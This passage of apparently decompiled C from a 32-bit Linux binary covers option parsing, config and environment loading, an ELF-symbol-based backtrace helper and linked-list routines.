      (*(char *)(local_c + param_1) != '\0' && (*(char *)(local_c + param_1) != param_3));
      local_c = local_c + 1) {
  }
  if (param_2 != (int *)0x0) {
    if (*(char *)(local_c + param_1) == param_3) {
      *param_2 = local_c + param_1 + 1;
    }
    else {
      *param_2 = local_c + param_1;
    }
  }
  return local_c;
}



/* FUNCTION add_value @ 0805c636 */

undefined4 add_value(int param_1,char *param_2,size_t param_3)

{
  void *__dest;
  undefined4 local_14;
  uint local_10;
  void *local_8;
  
  local_8 = *(void **)(param_1 + 0xc);
  local_10 = 0;
  if (*(int *)(param_1 + 0xc) == 0) {
    local_8 = malloc(0x10);
    if (local_8 == (void *)0x0) {
      return 0xffffffff;
    }
    *(void **)(param_1 + 0xc) = local_8;
  }
  else {
    for (; *(int *)(local_10 * 4 + (int)local_8) != 0; local_10 = local_10 + 1) {
    }
    if ((local_10 & 3) == 0) {
      local_8 = realloc(local_8,local_10 * 4 + 0x10);
      if (local_8 == (void *)0x0) {
        return 0xffffffff;
      }
      *(void **)(param_1 + 0xc) = local_8;
    }
  }
  if ((int)param_3 < 1) {
    param_3 = strlen(param_2);
  }
  __dest = malloc(param_3 + 1);
  if (__dest == (void *)0x0) {
    local_14 = 0xffffffff;
  }
  else {
    memcpy(__dest,param_2,param_3);
    *(undefined1 *)(param_3 + (int)__dest) = 0;
    *(void **)(local_10 * 4 + (int)local_8) = __dest;
    *(undefined4 *)((local_10 + 1) * 4 + (int)local_8) = 0;
    local_14 = 0;
  }
  return local_14;
}



/* FUNCTION add_long_vector @ 0805c76d */

undefined4 add_long_vector(int param_1,char *param_2,size_t param_3)

{
  ushort **ppuVar1;
  uint uVar2;
  undefined4 local_48;
  uint local_44;
  char *local_40;
  char local_3c [44];
  uint *local_10;
  
  local_10 = *(uint **)(param_1 + 0x10);
  if (*(int *)(param_1 + 0x10) == 0) {
    local_10 = malloc(0x10);
    if (local_10 == (uint *)0x0) {
      return 0xffffffff;
    }
    local_44 = 0;
    *(uint **)(param_1 + 0x10) = local_10;
  }
  else {
    local_44 = *local_10;
    if ((local_44 & 3) == 0) {
      local_10 = realloc(local_10,local_44 * 4 + 0x10);
      if (local_10 == (uint *)0x0) {
        return 0xffffffff;
      }
      *(uint **)(param_1 + 0x10) = local_10;
    }
  }
  while (ppuVar1 = __ctype_b_loc(), ((*ppuVar1)[*param_2] & 0x2000) != 0) {
    param_2 = param_2 + 1;
  }
  if ((int)param_3 < 1) {
    param_3 = strlen(param_2);
  }
  while (ppuVar1 = __ctype_b_loc(), ((*ppuVar1)[param_2[param_3 - 1]] & 0x2000) != 0) {
    param_3 = param_3 - 1;
  }
  if ((param_3 == 0) || (0x13 < (int)param_3)) {
    local_48 = 0xffffffff;
  }
  else {
    memcpy(local_3c,param_2,param_3);
    local_3c[param_3] = '\0';
    uVar2 = strtol(local_3c,&local_40,0);
    local_10[local_44 + 1] = uVar2;
    if ((local_3c == local_40) || (*local_40 != '\0')) {
      local_48 = 0xffffffff;
    }
    else {
      *local_10 = local_44 + 1;
      local_48 = 0;
    }
  }
  return local_48;
}



/* FUNCTION set_value @ 0805c8f8 */

undefined4 set_value(int param_1,char *param_2)

{
  char *pcVar1;
  
  if (*(int *)(param_1 + 0xc) != 0) {
    free(*(void **)(param_1 + 0xc));
  }
  pcVar1 = strdup(param_2);
  *(char **)(param_1 + 0xc) = pcVar1;
  return 0;
}



/* FUNCTION set_long_vector @ 0805c937 */

undefined4 set_long_vector(int param_1,undefined4 param_2)

{
  void *pvVar1;
  
  if (*(int *)(param_1 + 0x10) == 0) {
    pvVar1 = malloc(4);
    *(void **)(param_1 + 0x10) = pvVar1;
  }
  **(undefined4 **)(param_1 + 0x10) = param_2;
  return 0;
}



/* FUNCTION inc_vector @ 0805c975 */

undefined4 inc_vector(int param_1)

{
  void *pvVar1;
  
  if (*(int *)(param_1 + 0x10) == 0) {
    pvVar1 = malloc(4);
    *(void **)(param_1 + 0x10) = pvVar1;
  }
  **(int **)(param_1 + 0x10) = **(int **)(param_1 + 0x10) + 1;
  return 0;
}



/* FUNCTION setopt_arg @ 0805c9b0 */

undefined4 setopt_arg(int *param_1,char *param_2)

{
  undefined4 *puVar1;
  char *pcVar2;
  int iVar3;
  char *local_14;
  char *local_10;
  undefined4 *local_c;
  
  local_c = (undefined4 *)find_optent(*param_1);
  if (local_c == (undefined4 *)0x0) {
    local_c = malloc(0x18);
    memset(local_c,0,0x18);
    puVar1 = local_c;
    if (*param_1 != 0) {
      pcVar2 = strdup((char *)*param_1);
      *puVar1 = pcVar2;
    }
    local_c[1] = param_1[3];
    local_c[5] = app_optlist;
    app_optlist = local_c;
  }
  if ((param_1[3] & 0x80U) == 0) {
    if (param_1[3] == 0) {
      set_value(local_c,&DAT_08065ad8);
    }
    else if (param_1[3] == 2) {
      local_10 = (char *)strtol(param_2,&local_14,0);
      if ((local_14 == param_2) || (*local_14 != '\0')) {
        return 0xffffffff;
      }
      iVar3 = set_value(local_c,param_2);
      if (iVar3 < 0) {
        return 0xffffffff;
      }
      iVar3 = set_long_vector(local_c,local_10);
      if (iVar3 < 0) {
        return 0xffffffff;
      }
    }
    else {
      iVar3 = set_value(local_c,param_2);
      if (iVar3 < 0) {
        return 0xffffffff;
      }
    }
  }
  else if ((param_1[3] & 0xffffff7fU) == 0) {
    iVar3 = inc_vector(local_c);
    if (iVar3 < 0) {
      return 0xffffffff;
    }
  }
  else if ((param_1[3] & 0xffffff7fU) == 2) {
    while (*param_2 != '\0') {
      local_14 = (char *)parse_list(param_2,&local_10,0x2c);
      iVar3 = add_value(local_c,param_2,local_14);
      if (iVar3 < 0) {
        return 0xffffffff;
      }
      iVar3 = add_long_vector(local_c,param_2,local_14);
      if (iVar3 < 0) {
        return 0xffffffff;
      }
      param_2 = local_10;
    }
  }
  else {
    while (*param_2 != '\0') {
      local_10 = (char *)parse_list(param_2,&local_14,0x2c);
      add_value(local_c,param_2,local_10);
      param_2 = local_14;
    }
    local_c[4] = local_c[3];
  }
  return 0;
}



/* FUNCTION parse_args @ 0805cc03 */

int parse_args(int param_1,int param_2,undefined4 param_3)

{
  uchar *puVar1;
  char *pcVar2;
  int iVar3;
  char *pcVar4;
  undefined4 *puVar5;
  int iVar6;
  size_t local_14;
  uchar *local_c;
  int local_8;
  
  local_8 = 0;
  while( true ) {
    while( true ) {
      while( true ) {
        while( true ) {
          iVar3 = local_8 + 1;
          if (param_1 <= iVar3) {
            return 0;
          }
          pcVar2 = *(char **)(iVar3 * 4 + param_2);
          if (*pcVar2 == '-') break;
          iVar6 = find_option(param_3,0,0);
          if (*(int *)(iVar6 + 0xc) == 0) {
            fprintf(stderr,"Warning: no argument needed!\n");
          }
          setopt_arg(iVar6,*(undefined4 *)(iVar3 * 4 + param_2));
          local_8 = iVar3;
        }
        local_c = (uchar *)(pcVar2 + 1);
        if (*local_c == '-') break;
        local_8 = iVar3;
        if (*local_c == '\0') {
          iVar6 = find_option(param_3,0,0);
          if (*(int *)(iVar6 + 0xc) == 0) {
            fprintf(stderr,"Warning: no argument needed!\n");
          }
          setopt_arg(iVar6,*(undefined4 *)(iVar3 * 4 + param_2));
        }
        else {
          while (*local_c != '\0') {
            puVar1 = local_c + 1;
            iVar3 = find_option_short(param_3,(int)(char)*local_c);
            if (iVar3 == 0) {
              return local_8;
            }
            if ((*(uint *)(iVar3 + 0xc) & 0xffffff7f) == 0) {
              iVar3 = setopt_arg(iVar3,&DAT_08065ad8);
              local_c = puVar1;
              if (iVar3 < 0) {
                return -1;
              }
            }
            else {
              if ((*puVar1 != '\0') || (param_1 <= local_8 + 1)) {
                fprintf(stderr,"option \"-%c\" require an argument\n",*local_c);
                return -1;
              }
              local_8 = local_8 + 1;
              setopt_arg(iVar3,*(undefined4 *)(local_8 * 4 + param_2));
              local_c = puVar1;
            }
          }
        }
      }
      pcVar2 = pcVar2 + 2;
      if (*pcVar2 != '\0') break;
      local_8 = local_8 + 2;
      if (local_8 < param_1) {
        iVar3 = find_option(param_3,0,0);
        if (*(int *)(iVar3 + 0xc) == 0) {
          fprintf(stderr,"Warning: no argument needed!\n");
        }
        setopt_arg(iVar3,*(undefined4 *)(local_8 * 4 + param_2));
      }
    }
    pcVar4 = strchr(pcVar2,0x3d);
    if (pcVar4 == (char *)0x0) {
      local_14 = strlen(pcVar2);
    }
    else {
      local_14 = (int)pcVar4 - (int)pcVar2;
    }
    puVar5 = (undefined4 *)find_option(param_3,pcVar2,local_14);
    if (puVar5 == (undefined4 *)0x0) break;
    if ((puVar5[3] & 0xffffff7f) == 0) {
      if (pcVar4 != (char *)0x0) {
        fprintf(stderr,"Warning: option \"--%s\" should not have an argument\n",(char *)*puVar5);
      }
      iVar6 = setopt_arg(puVar5,0);
      local_8 = iVar3;
      if (iVar6 < 0) {
        return -1;
      }
    }
    else if (pcVar4 == (char *)0x0) {
      local_8 = local_8 + 2;
      if ((local_8 == param_1) ||
         ((**(char **)(local_8 * 4 + param_2) == '-' &&
          (*(char *)(*(int *)(local_8 * 4 + param_2) + 1) != '\0')))) {
        fprintf(stderr,"option \"%s\" require an argument\n",*(char **)(local_8 * 4 + param_2));
        return -1;
      }
      iVar3 = setopt_arg(puVar5,*(undefined4 *)(local_8 * 4 + param_2));
      if (iVar3 < 0) {
        return -1;
      }
    }
    else {
      iVar6 = setopt_arg(puVar5,pcVar4 + 1);
      local_8 = iVar3;
      if (iVar6 < 0) {
        return -1;
      }
    }
  }
  return iVar3;
}



/* FUNCTION parse_config_file @ 0805cfd5 */

void parse_config_file(undefined4 param_1,FILE *param_2)

{
  char *pcVar1;
  ushort **ppuVar2;
  size_t sVar3;
  undefined4 *puVar4;
  int iVar5;
  char *local_420;
  char *local_41c;
  char *local_418;
  char local_40c [1032];
  
  memset(local_40c,0,0x400);
  while (pcVar1 = fgets(local_40c,0x3ff,param_2), pcVar1 != (char *)0x0) {
    local_418 = local_40c;
    while (ppuVar2 = __ctype_b_loc(), ((*ppuVar2)[*local_418] & 0x2000) != 0) {
      local_418 = local_418 + 1;
    }
    if ((*local_418 != '#') && (*local_418 != '\0')) {
      sVar3 = strlen(local_418);
      local_41c = local_418 + sVar3;
      do {
        local_41c = local_41c + -1;
        ppuVar2 = __ctype_b_loc();
      } while (((*ppuVar2)[*local_41c] & 0x2000) != 0);
      *local_41c = '\0';
      local_420 = strchr(local_418,0x3d);
      local_41c = local_420;
      if (local_420 != (char *)0x0) {
        *local_420 = '\0';
        local_41c = local_420 + 1;
        while( true ) {
          local_420 = local_420 + -1;
          ppuVar2 = __ctype_b_loc();
          if (((*ppuVar2)[*local_420] & 0x2000) == 0) break;
          *local_420 = '\0';
        }
      }
      puVar4 = (undefined4 *)find_option(param_1,local_418,0);
      if (puVar4 == (undefined4 *)0x0) {
        fprintf(stderr,"invalid line %d\n",0);
      }
      else {
        iVar5 = find_optent(*puVar4);
        if (iVar5 == 0) {
          setopt_arg(puVar4,local_41c);
        }
      }
    }
  }
  return;
}



/* FUNCTION load_config_file @ 0805d1ba */

void load_config_file(int *param_1,char *param_2)

{
  int iVar1;
  char *param2;
  char *param3;
  char local_ac [140];
  int local_20;
  char *local_1c;
  FILE *local_18;
  int *local_14;
  int *local_10;
  
  local_10 = (int *)0x0;
  local_14 = param_1;
  do {
    if (*local_14 == 0) {
LAB_0805d1f1:
      if ((local_10 == (int *)0x0) || (iVar1 = app_getopt(*local_10,1,0), iVar1 == 0)) {
        param3 = param_2;
        param2 = getenv("HOME");
        sprintf(local_ac,"%s/.%src",param2,param3);
        local_18 = fopen(local_ac,"r");
        if (local_18 != (FILE *)0x0) {
          parse_config_file(param_1,local_18);
          fclose(local_18);
        }
        sprintf(local_ac,"/etc/%s.conf",param_2);
        local_18 = fopen(local_ac,"r");
        if (local_18 != (FILE *)0x0) {
          parse_config_file(param_1,local_18);
          fclose(local_18);
        }
        return;
      }
      local_20 = 0;
      while( true ) {
        iVar1 = local_20;
        local_20 = local_20 + 1;
        local_1c = (char *)app_getopt(*local_10,1,iVar1);
        if (local_1c == (char *)0x0) break;
        local_18 = fopen(local_1c,"r");
        if (local_18 != (FILE *)0x0) {
          parse_config_file(param_1,local_18);
          fclose(local_18);
        }
      }
      return;
    }
    if (local_14[3] == 0x7f) {
      local_10 = local_14;
      goto LAB_0805d1f1;
    }
    local_14 = local_14 + 5;
  } while( true );
}



/* FUNCTION load_env @ 0805d341 */

void load_env(int *param_1)

{
  char *pcVar1;
  int iVar2;
  int *local_8;
  
  for (local_8 = param_1; *local_8 != 0; local_8 = local_8 + 5) {
    if (local_8[2] != 0) {
      pcVar1 = getenv((char *)local_8[2]);
      if (pcVar1 != (char *)0x0) {
        iVar2 = find_optent(*local_8);
        if ((iVar2 == 0) || (*(int *)(iVar2 + 0xc) == 0)) {
          setopt_arg(local_8,pcVar1);
        }
      }
    }
  }
  return;
}



/* FUNCTION app_getoptv @ 0805d3b5 */

undefined4 app_getoptv(undefined4 param_1)

{
  int iVar1;
  undefined4 local_c;
  
  iVar1 = find_optent(param_1);
  if (iVar1 == 0) {
    local_c = 0;
  }
  else {
    local_c = *(undefined4 *)(iVar1 + 0x10);
  }
  return local_c;
}



/* FUNCTION app_getopt @ 0805d3e9 */

undefined4 app_getopt(undefined4 param_1,uint param_2,undefined4 *param_3)

{
  int iVar1;
  undefined4 local_28;
  undefined4 local_20;
  int local_1c;
  
  iVar1 = find_optent(param_1);
  if ((param_2 & 2) != 0) {
    if (iVar1 == 0) {
      local_28 = 0;
    }
    else {
      local_28 = *(undefined4 *)(iVar1 + 8);
    }
    *param_3 = local_28;
  }
  if (iVar1 == 0) {
    local_20 = 0;
  }
  else if ((param_2 & 1) == 0) {
    local_20 = *(undefined4 *)(iVar1 + 0xc);
  }
  else if ((*(uint *)(iVar1 + 4) & 0x80) == 0) {
    if (param_3 == (undefined4 *)0x0) {
      local_20 = *(undefined4 *)(iVar1 + 0xc);
    }
    else {
      local_20 = 0;
    }
  }
  else {
    for (local_1c = 0; local_1c < (int)param_3; local_1c = local_1c + 1) {
      if (*(int *)(local_1c * 4 + *(int *)(iVar1 + 0xc)) == 0) {
        return 0;
      }
    }
    local_20 = *(undefined4 *)(local_1c * 4 + *(int *)(iVar1 + 0xc));
  }
  return local_20;
}



/* FUNCTION app_opt_isset @ 0805d4fd */

undefined4 app_opt_isset(undefined4 param_1)

{
  int iVar1;
  long lVar2;
  undefined4 local_14;
  char *local_c;
  char *local_8;
  
  local_8 = (char *)app_getopt(param_1,0);
  if (local_8 == (char *)0x0) {
    dlog(0,"app_opt_isset","app.c",0x43d,"%s not set",param_1);
    local_14 = 0;
  }
  else {
    iVar1 = strcasecmp(local_8,"true");
    if (iVar1 == 0) {
      dlog(0,"app_opt_isset","app.c",0x442,"%s is set",param_1);
      local_14 = 1;
    }
    else {
      lVar2 = strtol(local_8,&local_c,0);
      if ((local_c == local_8) || (lVar2 == 0)) {
        dlog(0,"app_opt_isset","app.c",0x448,"%s not set",param_1);
        local_14 = 0;
      }
      else {
        dlog(0,"app_opt_isset","app.c",0x44c,"%s is set",param_1);
        local_14 = 1;
      }
    }
  }
  return local_14;
}



/* FUNCTION btrace_init @ 0805d614 */

undefined4 btrace_init(void)

{
  int iVar1;
  char *__file;
  undefined4 local_10;
  
  iVar1 = get_stack_end();
  if (iVar1 == -1) {
    local_10 = 0xffffffff;
  }
  else {
    __file = (char *)get_exec_name();
    if (__file == (char *)0x0) {
      local_10 = 0xffffffff;
    }
    else {
      iVar1 = open(__file,0);
      if (iVar1 == -1) {
        fprintf(stderr," couldn\'t open \"%s\"\n",__file);
        local_10 = 0xffffffff;
      }
      else {
        create_symtab(iVar1);
        free(__file);
        close(iVar1);
        local_10 = 0;
      }
    }
  }
  return local_10;
}



/* FUNCTION get_exec_name @ 0805d6bf */

char * get_exec_name(void)

{
  ssize_t sVar1;
  char *local_220;
  char local_21c [256];
  char local_11c [268];
  uint local_10;
  
  local_10 = getpid();
  snprintf(local_11c,0xff,"/proc/%u/exe",local_10);
  bzero(local_21c,0x100);
  sVar1 = readlink(local_11c,local_21c,0xff);
  if (sVar1 == -1) {
    perror("readlink");
    local_220 = (char *)0x0;
  }
  else {
    local_220 = strdup(local_21c);
  }
  return local_220;
}



/* FUNCTION create_symtab @ 0805d762 */

undefined4 create_symtab(int param_1)

{
  int iVar1;
  undefined4 local_a0;
  stat local_9c;
  int local_30;
  int local_2c;
  int local_28;
  void *local_24;
  int local_20;
  void *local_1c;
  int local_18;
  int local_14;
  int local_10;
  
  iVar1 = fstat(param_1,&local_9c);
  if (iVar1 == -1) {
    perror("fstat");
    local_a0 = 0xffffffff;
  }
  else {
    local_24 = mmap((void *)0x0,local_9c.st_size,1,1,param_1,0);
    local_1c = local_24;
    if (local_24 == (void *)0xffffffff) {
      perror("mmap");
      local_a0 = 0xffffffff;
    }
    else {
      iVar1 = check_sanity(local_24);
      if (iVar1 == -1) {
        local_a0 = 0xffffffff;
      }
      else {
        local_28 = (int)local_1c + *(int *)((int)local_24 + 0x20);
        local_10 = get_symtab_idx(local_28,*(undefined2 *)((int)local_24 + 0x30));
        if (local_10 == 0) {
          fprintf(stderr,"no symbols were associated to this file\n");
          local_a0 = 0xffffffff;
        }
        else {
          local_14 = get_strtab_idx(local_10 * 0x28 + local_28);
          if (local_14 == 0) {
            fprintf(stderr,"the symbol table didn\'t have an associated string table, wtf??\n");
            local_a0 = 0xffffffff;
          }
          else if (*(int *)(local_14 * 0x28 + 4 + local_28) == 3) {
            local_2c = *(int *)(local_14 * 0x28 + 0x10 + local_28);
            local_20 = local_2c + (int)local_1c;
            local_18 = get_num_syms(local_10 * 0x28 + local_28);
            if (local_18 == 0) {
              fprintf(stderr,"there were no symbols in the symbol table!\n");
              local_a0 = 0xffffffff;
            }
            else {
              local_2c = *(int *)(local_10 * 0x28 + 0x10 + local_28);
              local_30 = local_2c + (int)local_1c;
              fill_symtab(local_30,local_18,local_20);
              iVar1 = munmap(local_1c,local_9c.st_size);
              if (iVar1 == -1) {
                perror("munmap");
                local_a0 = 0xffffffff;
              }
              else {
                local_a0 = 0;
              }
            }
          }
          else {
            fprintf(stderr,"the associated string table for the symbol table is not valid!\n");
            local_a0 = 0xffffffff;
          }
        }
      }
    }
  }
  return local_a0;
}



/* FUNCTION check_sanity @ 0805d9ce */

undefined4 check_sanity(void *param_1)

{
  int iVar1;
  undefined4 local_8;
  
  iVar1 = memcmp(param_1,&DAT_08065cdf,4);
  if (iVar1 == 0) {
    if (*(char *)((int)param_1 + 4) == '\x01') {
      if (*(char *)((int)param_1 + 5) == '\0') {
        fprintf(stderr,"invalid data encoding\n");
        local_8 = 0xffffffff;
      }
      else if (*(char *)((int)param_1 + 6) == '\0') {
        fprintf(stderr,"invalid ELF file version\n");
        local_8 = 0xffffffff;
      }
      else if (*(short *)((int)param_1 + 0x10) == 2) {
        if (*(int *)((int)param_1 + 0x14) == 0) {
          fprintf(stderr,"wrong version number in ELF file\n");
          local_8 = 0xffffffff;
        }
        else if (*(int *)((int)param_1 + 0x1c) == 0) {
          fprintf(stderr,"program header not found\n");
          local_8 = 0xffffffff;
        }
        else if (*(int *)((int)param_1 + 0x20) == 0) {
          fprintf(stderr,"section header not found\n");
          local_8 = 0xffffffff;
        }
        else {
          local_8 = 0;
        }
      }
      else {
        fprintf(stderr,"not an executable ELF file\n");
        local_8 = 0xffffffff;
      }
    }
    else {
      fprintf(stderr,"file class not supported\n");
      local_8 = 0xffffffff;
    }
  }
  else {
    fprintf(stderr,"not a valid ELF file\n");
    local_8 = 0xffffffff;
  }
  return local_8;
}



/* FUNCTION get_symtab_idx @ 0805db3d */

int get_symtab_idx(int param_1,int param_2)

{
  int local_8;
  
  local_8 = 0;
  while( true ) {
    if (param_2 <= local_8) {
      return 0;
    }
    if (*(int *)(local_8 * 0x28 + 4 + param_1) == 2) break;
    local_8 = local_8 + 1;
  }
  return local_8;
}



/* FUNCTION get_strtab_idx @ 0805db88 */

undefined4 get_strtab_idx(int param_1)

{
  return *(undefined4 *)(param_1 + 0x18);
}



/* FUNCTION get_num_syms @ 0805db93 */

uint get_num_syms(int param_1)

{
  return *(uint *)(param_1 + 0x14) / *(uint *)(param_1 + 0x24);
}



/* FUNCTION fill_symtab @ 0805dbb2 */

void fill_symtab(int param_1,int param_2,int param_3)

{
  void *pvVar1;
  char *pcVar2;
  int local_18;
  int local_14;
  
  local_18 = 0;
  for (local_14 = 1; local_14 < param_2; local_14 = local_14 + 1) {
    if ((*(byte *)(local_14 * 0x10 + 0xc + param_1) & 0xf) == 2) {
      local_18 = local_18 + 1;
    }
  }
  btrace_st = calloc(local_18 + 1,0xc);
  if (btrace_st == (void *)0x0) {
    perror("calloc");
                    /* WARNING: Subroutine does not return */
    abort();
  }
  local_14 = 1;
  local_18 = 0;
  do {
    pvVar1 = btrace_st;
    if (param_2 <= local_14) {
      return;
    }
    if (((*(byte *)(local_14 * 0x10 + 0xc + param_1) & 0xf) == 2) &&
       (*(short *)(local_14 * 0x10 + 0xe + param_1) != 0)) {
      pcVar2 = strdup((char *)(param_3 + *(int *)(local_14 * 0x10 + param_1)));
      *(char **)(local_18 * 0xc + (int)pvVar1) = pcVar2;
      if (*(int *)(local_18 * 0xc + (int)btrace_st) == 0) {
        perror("strdup");
                    /* WARNING: Subroutine does not return */
        abort();
      }
      *(undefined4 *)(local_18 * 0xc + 4 + (int)btrace_st) =
           *(undefined4 *)(local_14 * 0x10 + 4 + param_1);
      *(int *)(local_18 * 0xc + 8 + (int)btrace_st) =
           *(int *)(local_14 * 0x10 + 8 + param_1) + *(int *)(local_18 * 0xc + 4 + (int)btrace_st);
      local_18 = local_18 + 1;
    }
    local_14 = local_14 + 1;
  } while( true );
}



/* FUNCTION addr_to_name @ 0805dd62 */

undefined4 addr_to_name(uint param_1)

{
  int local_8;
  
  if (btrace_st != 0) {
    for (local_8 = 0; *(int *)(local_8 * 0xc + btrace_st) != 0; local_8 = local_8 + 1) {
      if ((param_1 < *(uint *)(local_8 * 0xc + 8 + btrace_st)) &&
         (*(uint *)(local_8 * 0xc + 4 + btrace_st) <= param_1)) {
        return *(undefined4 *)(local_8 * 0xc + btrace_st);
      }
    }
  }
  return 0;
}



/* FUNCTION get_stack_end @ 0805de0b */

undefined4 get_stack_end(void)

{
  __pid_t param2;
  FILE *__stream;
  char *pcVar1;
  int iVar2;
  undefined4 local_334;
  void *local_324;
  void *local_320;
  char local_31c [256];
  char local_21c [256];
  char local_11c [16];
  char local_10c [264];
  
  param2 = getpid();
  sprintf(local_10c,"/proc/%d/maps",param2);
  __stream = fopen(local_10c,"r");
  if (__stream == (FILE *)0x0) {
    fprintf(stderr,"cannot open %s\n",local_10c);
    local_334 = 0xffffffff;
  }
  else {
    stack_end = (void *)0x0;
    while( true ) {
      pcVar1 = fgets(local_31c,0x100,__stream);
      if (pcVar1 == (char *)0x0) break;
      local_324 = (void *)0x0;
      local_320 = (void *)0x0;
      local_11c[0] = '\0';
      local_21c[0] = '\0';
      iVar2 = sscanf(local_31c,"%p-%p %s %*x %*s %*d %s",&local_320,&local_324,local_11c,local_21c);
      if (iVar2 < 3) {
        fprintf(stderr,"invalid line:\n%s",local_31c);
      }
      else if (stack_end < local_324) {
        stack_end = local_324;
      }
    }
    local_334 = 0;
  }
  return local_334;
}



/* FUNCTION __btrace_from @ 0805df77 */

int __btrace_from(undefined4 *param_1,undefined4 *param_2,int param_3,int param_4)

{
  int local_c;
  undefined4 *local_8;
  
  local_c = 0;
  for (local_8 = param_1; ((local_c < param_4 && (param_2 <= local_8)) && (local_8 <= stack_end));
      local_8 = (undefined4 *)*local_8) {
    *(undefined4 *)(local_c * 4 + param_3) = local_8[1];
    local_c = local_c + 1;
  }
  return local_c;
}



/* FUNCTION __btrace @ 0805dfcf */

void __btrace(void)

{
  __btrace_from();
  return;
}



/* FUNCTION btrace @ 0805dfe6 */

void btrace(undefined4 param_1,undefined4 param_2)

{
  __btrace(param_1,param_2);
  return;
}



/* FUNCTION btrace_symbols @ 0805dff9 */

int btrace_symbols(int param_1,int param_2)

{
  int iVar1;
  int aiStack_28 [4];
  undefined1 *local_18;
  int local_14;
  int local_10;
  int local_c;
  int local_8;
  
  local_18 = (undefined1 *)(aiStack_28 + 3);
  iVar1 = -(param_2 * 4 + 0x1eU & 0xfffffff0);
  aiStack_28[3] = (int)&local_10 + iVar1;
  *(int *)((int)aiStack_28 + iVar1 + 8) = param_2;
  *(int *)((int)aiStack_28 + iVar1 + 4) = aiStack_28[3];
  *(undefined4 *)((int)aiStack_28 + iVar1) = 0x805e02f;
  local_14 = __btrace();
  if (0 < local_14) {
    local_c = local_14;
    for (local_10 = 0; local_10 < local_c; local_10 = local_10 + 1) {
      *(undefined4 *)((int)aiStack_28 + iVar1 + 8) = *(undefined4 *)(aiStack_28[3] + local_10 * 4);
      *(undefined4 *)((int)aiStack_28 + iVar1 + 4) = 0x805e063;
      local_8 = addr_to_name();
      if (local_8 == 0) {
        *(undefined **)(local_10 * 4 + param_1) = &DAT_08065e11;
      }
      else {
        *(int *)(local_10 * 4 + param_1) = local_8;
      }
    }
    local_14 = local_c;
  }
  return local_14;
}



/* FUNCTION create_datalist @ 0805e0b0 */

undefined4 * create_datalist(void)

{
  undefined4 *local_10;
  undefined4 local_c;
  undefined4 *local_8;
  
  local_c = 0;
  local_8 = (undefined4 *)memblk_alloc(&local_c,0x18);
  if (local_8 == (undefined4 *)0x0) {
    local_10 = (undefined4 *)0x0;
  }
  else {
    bzero(local_8,0x18);
    *local_8 = local_c;
    local_10 = local_8;
  }
  return local_10;
}



/* FUNCTION datalist_ref @ 0805e104 */

void datalist_ref(int param_1)

{
  *(int *)(param_1 + 8) = *(int *)(param_1 + 8) + 1;
  return;
}



/* FUNCTION datalist_init @ 0805e10f */

void datalist_init(void *param_1)

{
  bzero(param_1,0x18);
  return;
}



/* FUNCTION datalist_free @ 0805e127 */

void datalist_free(int param_1)

{
  if (*(int *)(param_1 + 8) == 0) {
    memblk_free(param_1);
  }
  else {
    *(int *)(param_1 + 8) = *(int *)(param_1 + 8) + -1;
  }
  return;
}



/* FUNCTION datalist_allocmem @ 0805e14e */

void datalist_allocmem(undefined4 param_1,undefined4 param_2)

{
  memblk_alloc(param_1,param_2);
  return;
}



/* FUNCTION datalist_size @ 0805e167 */

undefined4 datalist_size(int param_1)

{
  return *(undefined4 *)(param_1 + 4);
}



/* FUNCTION datalist_insert @ 0805e172 */

undefined4 datalist_insert(int param_1,int param_2,undefined4 param_3)

{
  int iVar1;
  undefined4 local_18;
  int local_14;
  int local_10;
  int local_c;
  
  iVar1 = alloc_datalist_iterator(param_1);
  if (iVar1 == 0) {
    local_18 = 0xffffffff;
  }
  else {
    *(undefined4 *)(iVar1 + 4) = param_3;
    if (param_2 == 0) {
      *(undefined4 *)(iVar1 + 8) = *(undefined4 *)(param_1 + 0xc);
      *(int *)(param_1 + 0xc) = iVar1;
      if (*(int *)(param_1 + 0x10) == 0) {
        *(int *)(param_1 + 0x10) = iVar1;
      }
    }
    else if (param_2 < *(int *)(param_1 + 4)) {
      local_10 = *(int *)(param_1 + 0xc);
      local_c = local_10;
      for (local_14 = 0; (local_14 < *(int *)(param_1 + 4) && (local_14 != param_2));
          local_14 = local_14 + 1) {
        local_10 = local_c;
        local_c = *(int *)(local_c + 8);
      }
      *(int *)(iVar1 + 8) = local_c;
      *(int *)(local_10 + 8) = iVar1;
    }
    else {
      *(int *)(*(int *)(param_1 + 0x10) + 8) = iVar1;
      *(int *)(param_1 + 0x10) = iVar1;
    }
    *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + 1;
    local_18 = 0;
  }
  return local_18;
}



/* FUNCTION alloc_datalist_iterator @ 0805e25e */

void * alloc_datalist_iterator(int param_1)

{
  void *local_8;
  
  if (*(int *)(param_1 + 0x14) == 0) {
    local_8 = (void *)memblk_alloc(param_1,0xc);
    bzero(local_8,0xc);
  }
  else {
    local_8 = *(void **)(param_1 + 0x14);
    *(undefined4 *)(param_1 + 0x14) = *(undefined4 *)((int)local_8 + 8);
    *(undefined4 *)((int)local_8 + 8) = 0;
  }
  return local_8;
}



/* FUNCTION datalist_insert_type @ 0805e2b6 */

int datalist_insert_type(int param_1,int param_2,undefined4 param_3)

{
  undefined4 *puVar1;
  int local_18;
  int local_14;
  int local_10;
  
  local_18 = type_create(param_3);
  if (local_18 == 0) {
    local_18 = 0;
  }
  else {
    puVar1 = (undefined4 *)alloc_datalist_iterator(param_1);
    if (puVar1 == (undefined4 *)0x0) {
      type_free(param_3,local_18);
      local_18 = 0;
    }
    else {
      puVar1[1] = local_18;
      *puVar1 = param_3;
      if (param_2 == 0) {
        puVar1[2] = *(undefined4 *)(param_1 + 0xc);
        *(undefined4 **)(param_1 + 0xc) = puVar1;
        if (*(int *)(param_1 + 0x10) == 0) {
          *(undefined4 **)(param_1 + 0x10) = puVar1;
        }
      }
      else if (param_2 < *(int *)(param_1 + 4)) {
        local_10 = *(int *)(param_1 + 0xc);
        for (local_14 = 0; (local_14 < *(int *)(param_1 + 4) && (local_14 != param_2));
            local_14 = local_14 + 1) {
          local_10 = *(int *)(local_10 + 8);
        }
        puVar1[2] = local_10;
      }
      else {
        *(undefined4 **)(*(int *)(param_1 + 0x10) + 8) = puVar1;
        *(undefined4 **)(param_1 + 0x10) = puVar1;
      }
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + 1;
    }
  }
  return local_18;
}



/* FUNCTION datalist_append @ 0805e3ca */

undefined4 datalist_append(int param_1,undefined4 param_2)

{
  int iVar1;
  undefined4 local_c;
  
  iVar1 = alloc_datalist_iterator(param_1);
  if (iVar1 == 0) {
    local_c = 0xffffffff;
  }
  else {
    *(undefined4 *)(iVar1 + 4) = param_2;
